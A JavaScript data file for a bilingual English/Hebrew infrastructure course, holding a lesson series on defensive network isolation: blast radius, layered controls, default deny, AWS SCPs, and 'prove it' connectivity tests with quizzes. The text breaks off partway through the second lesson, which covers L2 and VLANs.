window.INFRA = window.INFRA || { lessons: [], glossary: [], scenarios: [] };
INFRA.paths = INFRA.paths || [];

/* Network isolation, layer by layer: a guided series (iso-0 .. iso-8).
   Every lesson ends with "Prove it": a command that must FAIL (blocked) and one that must SUCCEED (allowed). */
(function () {
  const T = (en, he) => ({ en, he });

  // ------------------------------------------------------------------ iso-0: the map
  INFRA.lessons.push({
    id: "iso-0-map",
    track: "networking",
    order: 140,
    icon: "🗺️",
    level: 2,
    minutes: 12,
    title: T("Isolation step 0: the map (blast radius, layers, defense in depth)", "בידוד שלב 0: המפה (blast radius, שכבות, defense in depth)"),
    tldr: T(
      "Isolation means deciding, for every pair of things, whether a packet may pass, and enforcing that at several independent layers (L2, L3, L4, cluster, L7/identity, data), so one mistake never opens everything. This series walks the layers one by one, and each step ends with a test that must fail.",
      "בידוד זה להחליט, לכל זוג רכיבים, אם packet מורשה לעבור, ולאכוף את זה בכמה שכבות בלתי תלויות (L2, L3, L4, cluster, L7 וזהות, data), כך שטעות אחת לא פותחת הכול. הסדרה הזו עוברת על השכבות אחת אחת, וכל שלב נגמר בבדיקה שחייבת להיכשל."
    ),
    intro: T(
      `<p>A security review lands on your desk with one question: "If somebody takes over the marketing WordPress server, can they reach the payments database?" You open the console. There are VPCs, security groups, a cluster, a firewall somebody bought two years ago. Every piece looks reasonable, and you still can't answer yes or no.</p>
<p>This series builds that answer one layer at a time. In this first step you get the map: what each layer can see, two rules that hold everywhere, and a small table of allowed flows. By the end you'll be able to run a first test from the wrong side of a wall and say which layer stopped you, or that none did.</p>`,
      `<p>סקירת אבטחה נוחתת אצלך עם שאלה אחת: "אם מישהו משתלט על שרת ה-WordPress של השיווק, הוא יכול להגיע ל-DB של התשלומים?". אתה פותח את ה-console. יש שם VPC-ים, security groups, cluster, ו-firewall שמישהו קנה לפני שנתיים. כל חלק נראה סביר, ועדיין אין לך תשובה של כן או לא.</p>
<p>הסדרה הזו בונה את התשובה שכבה אחרי שכבה. בשלב הראשון אתה מקבל את המפה: מה כל שכבה רואה, שני כללים שנכונים בכל מקום, וטבלה קטנה של הזרימות המותרות. בסוף תדע להריץ בדיקה ראשונה מהצד הלא נכון של הקיר, ולומר איזו שכבה עצרה אותך, או שאף אחת לא עצרה.</p>`
    ),
    analogy: T(
      "Think of an airport. The fence around the airfield is the account boundary. Terminals are VPCs. Gates that only open for one flight are subnets and route tables. The passport check is the firewall (L4). The boarding-pass scan that checks your name against this exact flight is L7 and identity. And the locked cockpit door is data-level encryption: even if you got onto the plane, you still can't fly it. Security people never trust one of these alone.",
      "תחשוב על שדה תעופה. הגדר מסביב למסלולים היא גבול ה-account. הטרמינלים הם VPC-ים. שערים שנפתחים רק לטיסה אחת הם subnets ו-route tables. ביקורת הדרכונים היא ה-firewall (L4). סריקת כרטיס העלייה למטוס, שבודקת את השם שלך מול הטיסה הספציפית הזו, היא L7 וזהות. ודלת תא הטייס הנעולה היא הצפנה ברמת ה-data: גם אם עלית למטוס, אתה עדיין לא יכול להטיס אותו. אנשי אבטחה אף פעם לא סומכים רק על אחד מהם."
    ),
    sections: [
      {
        h: T("Why isolate: blast radius, not perfection", "למה לבודד: blast radius, לא שלמות"),
        body: T(
          `<p>Start with what we're trying to achieve. The goal of isolation is not "nobody ever gets in". It is: <strong>when something gets in, it reaches as little as possible</strong>. That reach is called the <strong>blast radius</strong>. So assume that one thing will be compromised (a vulnerable library, a leaked key, an SSRF bug that makes your server send requests for the attacker) and ask: from that foothold, where can the attacker open a TCP connection?</p>
<p>Take the WordPress server from the review. In a <strong>flat network</strong> it can open <code>5432</code> on the payments database, so the blast radius is everything. In a <strong>segmented network</strong> the same server sits in a subnet with no route to the data tier, and its security group allows nothing outbound except 443 to a proxy. The break-in is the same, but now the blast radius is one box.</p>
<p>Isolation also protects you from yourselves. Think of a staging load test that points at the prod DB by mistake, or a dev script that deletes the wrong bucket. If staging physically cannot reach prod, that whole class of incident disappears.</p>
<blockquote>💡 Real world: in the 2013 Target breach, attackers entered with an HVAC contractor's credentials and moved from the vendor network to point-of-sale terminals, stealing about 40 million cards. Nothing stopped the vendor zone from reaching the payment zone. That is a blast-radius failure, not an authentication failure.</blockquote>
<p>So we want walls. Which ones are available, and what does each of them know about the traffic it stops?</p>`,
          `<p>נתחיל ממה שאנחנו מנסים להשיג. המטרה של בידוד היא לא "אף אחד אף פעם לא ייכנס". המטרה היא: <strong>כשמשהו כן נכנס, הוא מגיע לכמה שפחות</strong>. הטווח הזה נקרא <strong>blast radius</strong>. לכן תניח שמשהו אחד ייפרץ (ספרייה פגיעה, מפתח שדלף, או באג SSRF שגורם לשרת שלך לשלוח בקשות בשביל התוקף) ותשאל: מנקודת האחיזה הזו, לאן התוקף יכול לפתוח חיבור TCP?</p>
<p>קח את שרת ה-WordPress מהסקירה. ב<strong>רשת שטוחה</strong> הוא יכול לפתוח את <code>5432</code> על ה-DB של התשלומים, וה-blast radius הוא הכול. ב<strong>רשת מחולקת</strong> אותו שרת יושב ב-subnet בלי route לשכבת ה-data, וה-security group שלו לא מרשה שום יציאה חוץ מ-443 ל-proxy. הפריצה אותה פריצה, אבל עכשיו ה-blast radius הוא שרת אחד.</p>
<p>בידוד גם מגן עליך מעצמך. תחשוב על בדיקת עומס של staging שמכוונת בטעות ל-DB של prod, או על סקריפט dev שמוחק את ה-bucket הלא נכון. אם staging פיזית לא יכול להגיע ל-prod, כל סוג התקלות הזה נעלם.</p>
<blockquote>💡 מהשטח: בפריצה ל-Target ב-2013 התוקפים נכנסו עם ה-credentials של קבלן מיזוג אוויר, ועברו מרשת הספקים למסופי הקופה. בסוף נגנבו כ-40 מיליון כרטיסי אשראי. שום דבר לא מנע מאזור הספקים להגיע לאזור התשלומים. זה כשל של blast radius, לא של אימות.</blockquote>
<p>אז אנחנו רוצים קירות. אילו קירות יש, ומה כל אחד מהם יודע על התעבורה שהוא עוצר?</p>`
        )
      },
      {
        h: T("The layers, and what each one can actually see", "השכבות, ומה כל אחת באמת רואה"),
        body: T(
          `<p>Each layer makes its decision from different information. That is exactly why stacking them works: a mistake in one is caught by another that looks at different fields. Read the table from top to bottom, and pay attention to the second column. The last column says where in this series we build that wall.</p>
<table>
<tr><th>Layer</th><th>Decides on</th><th>Typical tools</th><th>Series step</th></tr>
<tr><td>Account / project</td><td>who owns the resource at all</td><td>AWS accounts + SCPs, Azure subscriptions, GCP projects</td><td>0 (this lesson)</td></tr>
<tr><td>L2 (data link)</td><td>MAC address, VLAN tag, broadcast domain</td><td>VLANs, private VLANs, VXLAN overlays</td><td>1</td></tr>
<tr><td>L3 (network)</td><td>IP address, is there a route at all</td><td>VPC/VNet, subnets, route tables, NAT, peering, TGW</td><td>2</td></tr>
<tr><td>L4 (transport)</td><td>IP + protocol + port, connection state</td><td>security groups, NACLs, NSGs, nftables</td><td>3</td></tr>
<tr><td>Cluster</td><td>Pod labels and namespaces</td><td>Kubernetes NetworkPolicy, Calico, Cilium</td><td>4</td></tr>
<tr><td>Private access</td><td>which private IP a cloud service answers on</td><td>PrivateLink, Private Endpoint, PSC, private DNS</td><td>5</td></tr>
<tr><td>L7 + identity</td><td>HTTP method, path, headers, workload/user identity</td><td>WAF, API gateway, mTLS, Istio AuthorizationPolicy, IAP</td><td>6</td></tr>
<tr><td>Egress</td><td>destination domain, DNS name</td><td>egress proxy, AWS Network Firewall, DNS firewall</td><td>7</td></tr>
<tr><td>Data</td><td>who holds the key</td><td>KMS, encryption at rest, row-level security</td><td>(see related lessons)</td></tr>
</table>
<p>Going down the rows from the account to L7, the walls get smarter and also more expensive. Lower layers are <strong>cheap and blunt</strong>: with no route there is no packet, the cloud fabric enforces it, and nothing inside a VM can bypass it. Higher layers are <strong>precise and expensive</strong>: an HTTP policy knows that <code>GET /balance</code> is fine and <code>POST /transfer</code> is not, but it needs a proxy that parses every request.</p>
<p>Good designs use both: blunt walls between big zones, precise checks on individual calls. Whichever layer you're working on, though, two rules decide whether the wall really holds.</p>`,
          `<p>כל שכבה מקבלת את ההחלטה שלה על סמך מידע אחר. בדיוק בגלל זה ערימה של שכבות עובדת: טעות באחת נתפסת על ידי שכבה אחרת, שמסתכלת על שדות אחרים. קרא את הטבלה מלמעלה למטה, ושים לב לעמודה השנייה. העמודה האחרונה אומרת איפה בסדרה אנחנו בונים את הקיר הזה.</p>
<table>
<tr><th>שכבה</th><th>מחליטה לפי</th><th>כלים נפוצים</th><th>שלב בסדרה</th></tr>
<tr><td>Account / project</td><td>מי בכלל הבעלים של המשאב</td><td>AWS accounts עם SCPs, Azure subscriptions, GCP projects</td><td>0 (השיעור הזה)</td></tr>
<tr><td>L2 (שכבת הקו)</td><td>כתובת MAC, תג VLAN, broadcast domain</td><td>VLANs, private VLANs, VXLAN overlays</td><td>1</td></tr>
<tr><td>L3 (שכבת הרשת)</td><td>כתובת IP, האם יש route בכלל</td><td>VPC/VNet, subnets, route tables, NAT, peering, TGW</td><td>2</td></tr>
<tr><td>L4 (שכבת התעבורה)</td><td>IP, פרוטוקול, port ומצב החיבור</td><td>security groups, NACLs, NSGs, nftables</td><td>3</td></tr>
<tr><td>Cluster</td><td>labels של Pod-ים ו-namespaces</td><td>Kubernetes NetworkPolicy, Calico, Cilium</td><td>4</td></tr>
<tr><td>גישה פרטית</td><td>על איזה IP פרטי שירות הענן עונה</td><td>PrivateLink, Private Endpoint, PSC, private DNS</td><td>5</td></tr>
<tr><td>L7 וזהות</td><td>HTTP method, path, headers, זהות של workload או משתמש</td><td>WAF, API gateway, mTLS, Istio AuthorizationPolicy, IAP</td><td>6</td></tr>
<tr><td>Egress</td><td>domain היעד, שם ה-DNS</td><td>egress proxy, AWS Network Firewall, DNS firewall</td><td>7</td></tr>
<tr><td>Data</td><td>למי יש את המפתח</td><td>KMS, הצפנה at rest, row-level security</td><td>(בשיעורים הקשורים)</td></tr>
</table>
<p>ככל שיורדים בשורות, מה-account ועד L7, הקירות נעשים חכמים יותר וגם יקרים יותר. השכבות הנמוכות <strong>זולות וגסות</strong>: אין route, אין packet, ה-fabric של הענן אוכף את זה, ושום דבר בתוך VM לא יכול לעקוף את זה. השכבות הגבוהות <strong>מדויקות ויקרות</strong>: policy של HTTP יודע ש-<code>GET /balance</code> בסדר ו-<code>POST /transfer</code> לא, אבל הוא צריך proxy שמפרסר כל בקשה.</p>
<p>תכנון טוב משתמש בשני הסוגים: קירות גסים בין אזורים גדולים, ובדיקות מדויקות על קריאות בודדות. אבל בכל שכבה שתעבוד עליה, שני כללים קובעים אם הקיר באמת מחזיק.</p>`
        )
      },
      {
        h: T("Two rules for every wall: default deny, independent layers", "שני כללים לכל קיר: default deny ושכבות בלתי תלויות"),
        body: T(
          `<p>The first rule is <strong>default deny</strong>. Start from "nothing talks to anything", then add explicit allows. The opposite ("allow all, block the bad stuff") fails silently: every new service is exposed until someone remembers to block it. Most tools can work this way. A custom AWS NACL denies everything until you add rules, a Kubernetes NetworkPolicy with <code>podSelector: {}</code> and no rules denies everything in its namespace, and an Istio <code>AuthorizationPolicy</code> with an empty spec allows nothing.</p>
<p>The second rule is <strong>independent layers</strong>, which is what people mean by defense in depth. Two walls only help if one mistake can't remove both. A security group and a NetworkPolicy written by the same Terraform module from the same variable are <em>one</em> wall, not two. A route table owned by the network team plus a security group (SG) owned by the app team are two.</p>
<p>Default deny forces a question: what do we allow? Write down the <strong>intended flows</strong> before you touch any config. A small table is enough. In this one, look mainly at the last line:</p>
<pre>from            to              port   why
internet        alb             443    users
alb             web (app tier)  8080   http
web             orders-api      8443   internal API, mTLS
orders-api      postgres        5432   data
orders-api      api.stripe.com  443    payments (egress allowlist)
everything else                        DENY</pre>
<p>Five flows are allowed, each with a reason, and everything else is denied without having to be listed. This table is your <strong>connectivity matrix</strong>. Every step of the series implements part of it, and the last step (8) turns it into automated tests.</p>
<blockquote>⚠️ Production tip: if you can't write this table for a system, you are not ready to add default deny to it. Turn on flow logs first (step 8), collect a week of real traffic, and build the table from evidence.</blockquote>
<p>Now that we know what may talk to what, where do we put the first and biggest wall?</p>`,
          `<p>הכלל הראשון הוא <strong>default deny</strong>. מתחילים מ"שום דבר לא מדבר עם שום דבר", ואז מוסיפים allows מפורשים. ההפך ("לאפשר הכול ולחסום את הרע") נכשל בשקט: כל שירות חדש חשוף עד שמישהו נזכר לחסום אותו. רוב הכלים יודעים לעבוד ככה. NACL מותאם ב-AWS חוסם הכול עד שמוסיפים חוקים, NetworkPolicy ב-Kubernetes עם <code>podSelector: {}</code> ובלי חוקים חוסמת הכול ב-namespace שלה, ו-<code>AuthorizationPolicy</code> של Istio עם spec ריק לא מרשה כלום.</p>
<p>הכלל השני הוא <strong>שכבות בלתי תלויות</strong>, ולזה מתכוונים כשאומרים defense in depth. שני קירות עוזרים רק אם טעות אחת לא יכולה להפיל את שניהם. כש-security group ו-NetworkPolicy נכתבים מאותו מודול Terraform ומאותו משתנה, הם קיר <em>אחד</em>, לא שניים. לעומת זאת, route table שצוות הרשת מחזיק ו-security group (בקיצור SG) שצוות האפליקציה מחזיק הם שניים.</p>
<p>ברגע שהכול חסום כברירת מחדל, צריך לענות על שאלה: מה כן מאפשרים? כתוב את <strong>הזרימות המתוכננות</strong> לפני שאתה נוגע בקונפיגורציה. טבלה קטנה מספיקה. בטבלה הזו, הסתכל בעיקר על השורה האחרונה:</p>
<pre>from            to              port   why
internet        alb             443    users
alb             web (app tier)  8080   http
web             orders-api      8443   internal API, mTLS
orders-api      postgres        5432   data
orders-api      api.stripe.com  443    payments (egress allowlist)
everything else                        DENY</pre>
<p>חמש זרימות מותרות, לכל אחת יש סיבה, וכל השאר חסום בלי שצריך לרשום אותו. הטבלה הזו היא ה-<strong>connectivity matrix</strong> שלך. כל שלב בסדרה מממש חלק ממנה, והשלב האחרון (8) הופך אותה לבדיקות אוטומטיות.</p>
<blockquote>⚠️ טיפ לפרודקשן: אם אתה לא מסוגל לכתוב את הטבלה הזו למערכת, אתה עוד לא מוכן להוסיף לה default deny. קודם תדליק flow logs (שלב 8), תאסוף שבוע של תעבורה אמיתית, ותבנה את הטבלה מראיות.</blockquote>
<p>עכשיו, כשברור מי מדבר עם מי, איפה שמים את הקיר הראשון והגדול ביותר?</p>`
        )
      },
      {
        h: T("The account boundary: the wall above all walls", "גבול ה-account: הקיר שמעל כל הקירות"),
        body: T(
          `<p>Before any packet rule, decide <strong>where resources live</strong>. Use a separate AWS account, Azure subscription or GCP project for each environment (prod, staging, dev) and for each sensitive domain (payments, logging, security tooling). That gives you separate IAM, separate networks with no route between them by default, separate quotas and a separate bill.</p>
<p>On top of the accounts you can set guardrails at the organization level, which nobody inside an account can override. In AWS these are SCPs (service control policies). This one blocks two actions that open a network to the outside. The <code>Condition</code> at the end says who is exempt:</p>
<pre>// AWS SCP: workload accounts may never attach an Internet Gateway
{ "Version": "2012-10-17",
  "Statement": [{ "Effect": "Deny",
    "Action": ["ec2:AttachInternetGateway", "ec2:CreateVpcPeeringConnection"],
    "Resource": "*",
    "Condition": { "ArnNotLike": {
      "aws:PrincipalArn": "arn:aws:iam::*:role/NetworkAdmin" } } }] }</pre>
<p>Even an administrator of a workload account can't attach an Internet Gateway or create a VPC peering here. Only the <code>NetworkAdmin</code> role can. That makes the account the cheapest hard wall you have: creating one is free, and it removes whole categories of mistakes.</p>
<p>How to choose the layout is covered in <a href="#/lesson/plan-environments-namespaces">the lesson on environments and namespaces</a>. This series assumes you already have it and goes down into the network. Every step has the same shape: the idea, the real config, the common mistakes, and a final section called <strong>Prove it</strong>, with a command that must be <em>blocked</em> and one that must be <em>allowed</em>. A wall you haven't seen block something is a rumor, so let's test one now.</p>`,
          `<p>לפני כל חוק על packets, מחליטים <strong>איפה המשאבים גרים</strong>. פותחים AWS account, Azure subscription או GCP project נפרדים לכל סביבה (prod, staging, dev) ולכל תחום רגיש (תשלומים, לוגים, כלי אבטחה). ככה מקבלים IAM נפרד, רשתות נפרדות בלי route ביניהן כברירת מחדל, quotas נפרדות וחשבונית נפרדת.</p>
<p>מעל ה-accounts אפשר לשים מעקות ברמת הארגון, שאף אחד בתוך ה-account לא יכול לעקוף. ב-AWS קוראים להם SCPs (קיצור של service control policies). זה שכאן חוסם שתי פעולות שפותחות רשת החוצה. ה-<code>Condition</code> שבסוף אומר מי פטור מהחסימה:</p>
<pre>// AWS SCP: workload accounts may never attach an Internet Gateway
{ "Version": "2012-10-17",
  "Statement": [{ "Effect": "Deny",
    "Action": ["ec2:AttachInternetGateway", "ec2:CreateVpcPeeringConnection"],
    "Resource": "*",
    "Condition": { "ArnNotLike": {
      "aws:PrincipalArn": "arn:aws:iam::*:role/NetworkAdmin" } } }] }</pre>
<p>גם אדמין של workload account לא יכול כאן לחבר Internet Gateway או ליצור VPC peering. רק ה-role בשם <code>NetworkAdmin</code> יכול. לכן ה-account הוא הקיר הקשיח הכי זול שיש לך: פתיחה שלו לא עולה כסף, והוא מעלים קטגוריות שלמות של טעויות.</p>
<p>איך לבחור את המבנה מוסבר ב<a href="#/lesson/plan-environments-namespaces">שיעור על סביבות ו-namespaces</a>. הסדרה הזו מניחה שהוא כבר קיים, ויורדת לתוך הרשת. לכל שלב אותו מבנה: הרעיון, הקונפיגורציה האמיתית, הטעויות הנפוצות, ופרק אחרון בשם <strong>להוכיח שזה עובד</strong>, עם פקודה שחייבת <em>להיחסם</em> ופקודה שחייבת <em>לעבור</em>. קיר שלא ראית חוסם משהו הוא שמועה, אז בוא נבדוק אחד עכשיו.</p>`
        )
      },
      {
        h: T("Prove it: your first isolation test", "להוכיח שזה עובד: בדיקת הבידוד הראשונה שלך"),
        body: T(
          `<p>Before changing anything, measure today's blast radius. From a dev or staging machine, try to reach prod. The first command tries to open a connection, and the second only asks whether the name exists:</p>
<pre># from a staging pod or VM
$ nc -zv -w 3 prod-db.internal.example.com 5432
nc: connect to prod-db.internal.example.com port 5432 (tcp) timed out: Operation now in progress
# GOOD: no route / dropped. A "succeeded!" here is a finding.

$ getent hosts prod-db.internal.example.com
# even better: staging can't even resolve prod names (separate private DNS zones)</pre>
<p>Here both answers are good: the connection timed out, and staging doesn't even know the name. The type of the result matters as much as the failure itself, because it tells you <em>which</em> layer said no:</p>
<table>
<tr><th>What you see</th><th>Usually means</th></tr>
<tr><td><code>timed out</code></td><td>packet silently dropped: no route, SG/NACL/NetworkPolicy drop</td></tr>
<tr><td><code>Connection refused</code></td><td>the packet arrived, nothing listens (or a host firewall REJECT) - the network is <em>open</em></td></tr>
<tr><td><code>Name or service not known</code></td><td>DNS isolation: the name doesn't exist from here</td></tr>
<tr><td>HTTP <code>403</code> with a policy message</td><td>L7 / identity layer denied it (step 6)</td></tr>
</table>
<p>The row that misleads people is the second one.</p>
<blockquote>⚠️ "Connection refused" is <strong>not</strong> a pass. It proves the network path exists; only the service happened to be down. Isolation tests should expect a timeout or an explicit policy denial.</blockquote>
<p>Now you can answer the security review. Run <code>nc</code> from the WordPress server to the payments database: a timeout means a wall is standing, and "succeeded" or "refused" means the path is open. Remember three things from this step: assume a breach and ask what it reaches, start from deny, and don't count two walls that fall together as two.</p>
<p>Next we start at the bottom, where two machines can talk without passing any firewall at all: <a href="#/lesson/iso-1-l2">step 1, L2</a>. If the layer numbers are new to you, read <a href="#/lesson/net-osi-tcpip">the OSI and TCP/IP lesson</a> first.</p>`,
          `<p>לפני שמשנים משהו, מודדים את ה-blast radius של היום. ממכונת dev או staging, נסה להגיע ל-prod. הפקודה הראשונה מנסה לפתוח חיבור, והשנייה רק שואלת אם השם קיים:</p>
<pre># from a staging pod or VM
$ nc -zv -w 3 prod-db.internal.example.com 5432
nc: connect to prod-db.internal.example.com port 5432 (tcp) timed out: Operation now in progress
# GOOD: no route / dropped. A "succeeded!" here is a finding.

$ getent hosts prod-db.internal.example.com
# even better: staging can't even resolve prod names (separate private DNS zones)</pre>
<p>כאן שתי התשובות טובות: החיבור נגמר ב-timeout, ו-staging אפילו לא מכיר את השם. סוג התוצאה חשוב לא פחות מהכישלון עצמו, כי הוא אומר לך <em>איזו</em> שכבה אמרה לא:</p>
<table>
<tr><th>מה אתה רואה</th><th>בדרך כלל אומר</th></tr>
<tr><td><code>timed out</code></td><td>ה-packet נזרק בשקט: אין route, או drop של SG, NACL או NetworkPolicy</td></tr>
<tr><td><code>Connection refused</code></td><td>ה-packet הגיע ואף אחד לא מאזין (או REJECT של firewall על המכונה). הרשת <em>פתוחה</em></td></tr>
<tr><td><code>Name or service not known</code></td><td>בידוד DNS: השם לא קיים מהמקום הזה</td></tr>
<tr><td>HTTP <code>403</code> עם הודעת policy</td><td>שכבת L7 או הזהות דחתה (שלב 6)</td></tr>
</table>
<p>השורה שמטעה אנשים היא השנייה.</p>
<blockquote>⚠️ התשובה <code>Connection refused</code> היא <strong>לא</strong> הצלחה של הבדיקה. היא מוכיחה שהמסלול ברשת קיים, ורק במקרה השירות היה למטה. בדיקות בידוד צריכות לצפות ל-timeout או לדחייה מפורשת של policy.</blockquote>
<p>עכשיו אתה יכול לענות לסקירת האבטחה. מריצים <code>nc</code> משרת ה-WordPress ל-DB של התשלומים: timeout אומר שיש קיר, ותשובה של "succeeded" או "refused" אומרת שהמסלול פתוח. מהשלב הזה כדאי לזכור שלושה דברים: תניח פריצה ותשאל לאן היא מגיעה, תתחיל מחסימה, ואל תספור שני קירות שנופלים ביחד כשניים.</p>
<p>עכשיו מתחילים מלמטה, במקום שבו שתי מכונות מדברות בלי לעבור שום firewall: <a href="#/lesson/iso-1-l2">שלב 1, שכבת L2</a>. אם מספרי השכבות חדשים לך, קרא קודם את <a href="#/lesson/net-osi-tcpip">השיעור על OSI ו-TCP/IP</a>.</p>`
        )
      }
    ],
    diagram: `            account / org boundary (SCPs)
  +--------------------------------------------------------+
  |  VPC (L3: routes)                                       |
  |   +-- public subnet ---+   +-- app subnet ---+          |
  |   | ALB  [SG: 443 in]  |-->| pods [NetPol]   |--mTLS--> |  L7/identity
  |   +--------------------+   +--------|--------+          |
  |                                     | SG: 5432 from app  |  L4
  |                            +-- data subnet (no NAT) --+ |
  |                            | postgres (KMS-encrypted) | |  data
  |                            +--------------------------+ |
  |   egress: app -> proxy allowlist -> NAT -> internet      |
  +--------------------------------------------------------+
  test each arrow: allowed must pass, everything else must time out`,
    handsOn: [
      { cmd: "nc -zv -w 3 <prod-db-host> 5432", what: T("From a staging host: the connection must time out. If it succeeds, staging can reach prod and your blast radius is the whole company.", "ממכונת staging: החיבור חייב להיגמר ב-timeout. אם הוא מצליח, staging מגיע ל-prod וה-blast radius שלך הוא כל החברה.") },
      { cmd: "aws organizations list-policies --filter SERVICE_CONTROL_POLICY --query 'Policies[].Name'", what: T("List the org-level guardrails (SCPs). No custom SCPs usually means every account admin can open anything.", "להציג את המעקות ברמת ה-org (SCPs). אין SCPs מותאמים בדרך כלל אומר שכל admin של account יכול לפתוח הכול.") },
      { cmd: "aws ec2 describe-vpcs --query 'Vpcs[].[VpcId,CidrBlock,IsDefault]' --output table", what: T("Inventory the VPCs in an account. A default VPC still in use in prod is a classic audit finding: every subnet in it is public.", "מלאי של ה-VPC-ים ב-account. Default VPC שעדיין בשימוש ב-prod הוא ממצא audit קלאסי: כל subnet בו ציבורי.") }
    ],
    mnemonic: T(
      "\"Assume breach, shrink the blast\": every wall answers one question, \"from here, what can I reach?\" And: \"refused is open, timeout is closed\".",
      "\"תניח פריצה, תקטין את הפיצוץ\": כל קיר עונה על שאלה אחת, \"מכאן, לאן אני מגיע?\". ובנוסף: \"refused זה פתוח, timeout זה סגור\"."
    ),
    pitfalls: [
      T("Counting two controls generated from the same variable as two layers. If one typo opens both, it's one wall.", "לספור שתי בקרות שנוצרות מאותו משתנה כשתי שכבות. אם typo אחד פותח את שתיהן, זה קיר אחד."),
      T("Treating 'Connection refused' as proof of isolation. It proves the path is open.", "להתייחס ל-'Connection refused' כהוכחה לבידוד. הוא מוכיח שהמסלול פתוח."),
      T("Starting with default-deny before knowing the real flows. You'll break production and the team will roll the whole idea back.", "להתחיל עם default deny לפני שיודעים מה הזרימות האמיתיות. תשבור את פרודקשן, והצוות יעשה rollback לכל הרעיון."),
      T("Sharing one account between prod and dev 'temporarily'. Temporary network shortcuts tend to live for years.", "לחלוק account אחד בין prod ל-dev 'זמנית'. קיצורי דרך זמניים ברשת נוטים לחיות שנים.")
    ],
    interview: [
      {
        q: T("What is blast radius and how do you reduce it in a cloud network?", "מה זה blast radius ואיך מקטינים אותו ברשת בענן?"),
        a: T("It's how much an attacker or a bad change can reach from one compromised point. You reduce it in layers: separate accounts per environment, VPCs with no default routes between them, private subnets for data, security groups referencing each other instead of CIDRs, default-deny NetworkPolicy in clusters, egress allowlists and identity-based L7 policy. Then you test each wall from the 'wrong side'.", "זה כמה תוקף או שינוי שגוי יכולים להגיע מנקודה פרוצה אחת. מקטינים בשכבות: accounts נפרדים לכל סביבה, VPC-ים בלי routes ביניהם כברירת מחדל, subnets פרטיים ל-data, security groups שמפנים אחד לשני במקום ל-CIDRs, NetworkPolicy של default deny ב-clusters, allowlists ל-egress ו-policy מבוסס זהות ב-L7. ואז בודקים כל קיר מ'הצד הלא נכון'.")
      },
      {
        q: T("Why isn't one strong firewall enough?", "למה firewall אחד חזק לא מספיק?"),
        a: T("Because it's a single point of misconfiguration and it only sees what passes through it. East-west traffic inside a zone never crosses it, and one bad rule opens everything behind it. Independent layers that look at different data (routes, ports, labels, identity) mean one mistake is caught by another.", "כי זו נקודת כשל אחת לקונפיגורציה, והוא רואה רק מה שעובר דרכו. תעבורת east-west בתוך אזור אף פעם לא חוצה אותו, וחוק שגוי אחד פותח את כל מה שמאחוריו. שכבות בלתי תלויות שמסתכלות על מידע שונה (routes, ports, labels, זהות) אומרות שטעות אחת נתפסת על ידי שכבה אחרת.")
      }
    ],
    quiz: [
      {
        q: T("From a staging pod, nc to the prod DB returns 'Connection refused'. What does it tell you?", "מ-Pod ב-staging, הרצת nc ל-DB של prod מחזירה 'Connection refused'. מה זה אומר?"),
        options: [
          T("Isolation works: the connection was refused", "הבידוד עובד: החיבור נדחה"),
          T("The network path from staging to prod is open; only nothing listened on that port", "המסלול ברשת מ-staging ל-prod פתוח; רק שאף אחד לא האזין על ה-port הזה"),
          T("DNS isolation is working", "בידוד ה-DNS עובד"),
          T("An L7 policy denied it", "Policy של L7 דחה את זה")
        ],
        answer: 1,
        explain: T("Refused means a TCP RST came back from the destination host, so packets reached it. A real network block usually shows up as a timeout.", "Refused אומר ש-TCP RST חזר ממכונת היעד, כלומר ה-packets הגיעו אליה. חסימה אמיתית ברשת בדרך כלל נראית כמו timeout.")
      },
      {
        q: T("Which layer is the cheapest hard boundary with separate IAM, network and billing?", "איזו שכבה היא הגבול הקשיח הזול ביותר, עם IAM, רשת וחיוב נפרדים?"),
        options: [T("A Kubernetes namespace", "namespace ב-Kubernetes"), T("A security group", "security group"), T("A separate cloud account / subscription / project", "account, subscription או project נפרד בענן"), T("A VLAN", "VLAN")],
        answer: 2,
        explain: T("Accounts separate everything at once and are free to create. Namespaces and SGs live inside an account and share its IAM.", "Accounts מפרידים הכול בבת אחת ופתיחה שלהם בחינם. Namespaces ו-SGs חיים בתוך account וחולקים את ה-IAM שלו.")
      },
      {
        q: T("Your SG and your NetworkPolicy are both rendered from the same Terraform variable `allowed_cidrs`. How many independent walls do you have?", "ה-SG וה-NetworkPolicy שלך נוצרים שניהם מאותו משתנה Terraform בשם `allowed_cidrs`. כמה קירות בלתי תלויים יש לך?"),
        options: [T("Two", "שניים"), T("Effectively one: one bad value opens both", "למעשה אחד: ערך שגוי אחד פותח את שניהם"), T("Zero", "אפס"), T("Three, counting Terraform", "שלושה, אם סופרים את Terraform")],
        answer: 1,
        explain: T("Defense in depth needs failure independence. A shared source of truth for both means a single mistake defeats both.", "Defense in depth דורש שהכשלים יהיו בלתי תלויים. מקור אמת משותף לשניהם אומר שטעות אחת מפילה את שניהם.")
      }
    ],
    related: ["net-isolation", "pr-network-isolation-deep", "plan-environments-namespaces", "net-osi-tcpip", "iso-1-l2"]
  });

  // ------------------------------------------------------------------ iso-1: L2
  INFRA.lessons.push({
    id: "iso-1-l2",
    track: "networking",
    order: 141,
    icon: "🔌",
    level: 2,
    minutes: 13,
    title: T("Isolation step 1: L2 (VLANs, private VLANs, ARP spoofing, VXLAN)", "בידוד שלב 1: L2 (VLANs, private VLANs, ARP spoofing, VXLAN)"),
    tldr: T(
      "At L2 two machines are 'neighbors' if they share a broadcast domain: they can ARP for each other and talk without any router or firewall in between. VLANs split one switch into many broadcast domains, private VLANs isolate ports inside one VLAN, and clouds and Kubernetes rebuild L2 virtually with VXLAN, which is why in AWS you can't even ARP-spoof.",
      "ב-L2 שתי מכונות הן 'שכנות' אם הן חולקות broadcast domain: הן יכולות לשלוח ARP אחת לשנייה ולדבר בלי router או firewall באמצע. VLANs מחלקים switch אחד להרבה broadcast domains, private VLANs מבודדים ports בתוך VLAN אחד, וענן ו-Kubernetes בונים L2 מחדש בצורה וירטואלית עם VXLAN. בגלל זה ב-AWS אתה אפילו לא יכול לעשות ARP spoofing."
    ),
    intro: T(
      `<p>The company bought a central firewall and routed every subnet through it. A month later a laptop in the office picks up malware, and within an hour it has scanned every machine in the same network. The firewall log shows nothing. Its rules are fine. The traffic simply never went through it.</p>
<p>To understand how, we go down to L2, the layer where neighbors talk directly. By the end you'll know who counts as a neighbor, how VLANs split them up, and what is left of all this in a cloud VPC and in Kubernetes. Then you'll build a small switch on one Linux machine and watch a ping fail inside a single subnet.</p>`,
